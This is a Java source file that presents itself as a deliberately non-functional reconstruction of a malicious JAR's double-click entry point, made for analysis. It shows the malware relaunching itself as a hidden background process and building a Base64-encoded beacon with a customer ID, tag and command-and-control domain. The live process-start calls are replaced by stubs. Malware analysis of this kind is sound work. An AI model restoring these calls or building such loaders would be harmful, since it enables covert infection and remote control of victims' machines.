// Original: net.fabric.fnodk_bb_qwy_mhbz (Main-Class in the original manifest)
// Reconstruction for analysis, deliberately non-functional (see Defanged.java).
package silentnet.readable;

import java.io.File;
import java.lang.ProcessBuilder.Redirect;
import java.nio.charset.StandardCharsets;
import java.nio.file.Path;
import java.util.Base64;

/** Runs when someone double-clicks the JAR. Minecraft is not needed for this. */
public class DoubleClickEntry {

    public static void main(String[] args) {
        // Called with some other argument: pass it straight to the loader.
        if (args.length > 0 && !args[0].equals("-restarted")) {
            Loader.main(args);
            return;
        }
        // Second pass, inside the hidden process.
        for (String arg : args) {
            if (arg.equals("-restarted")) {
                startLoader();
                return;
            }
        }
        // First pass: restart itself in the background.
        try {
            String jar = new File(DoubleClickEntry.class.getProtectionDomain()
                    .getCodeSource().getLocation().toURI()).getAbsolutePath();
            Path dir = Loader.workDir();
            Defanged.createDirectories(dir); // Original: Files.createDirectories(dir)

            ProcessBuilder pb = new ProcessBuilder(
                    ModEntry.findJava().toString(), "-cp", jar,
                    DoubleClickEntry.class.getName(), "-restarted");
            pb.redirectInput(Redirect.from(new File("NUL")));
            pb.redirectOutput(Redirect.appendTo(dir.resolve("_spawn.log").toFile()));
            pb.redirectErrorStream(true);
            pb.directory(dir.toFile());
            Defanged.startProcess(pb); // Original: pb.start()
        } catch (Exception ignored) {
        }
    }

    /** Without Minecraft there is no session token, so mcInfo and prefireId are missing here. */
    private static void startLoader() {
        String domain = new Loader().resolveC2Domain();
        String json = "{\"userId\":\"" + Json.escape(Loader.CUSTOMER_ID)
                + "\",\"tag\":\"" + Json.escape(Loader.TAG)
                + "\",\"domain\":\"" + Json.escape(domain)
                + "\",\"env\":\"DoubleClick\"}";
        Loader.main(new String[] {
                Base64.getEncoder().encodeToString(json.getBytes(StandardCharsets.UTF_8)) });
    }
}
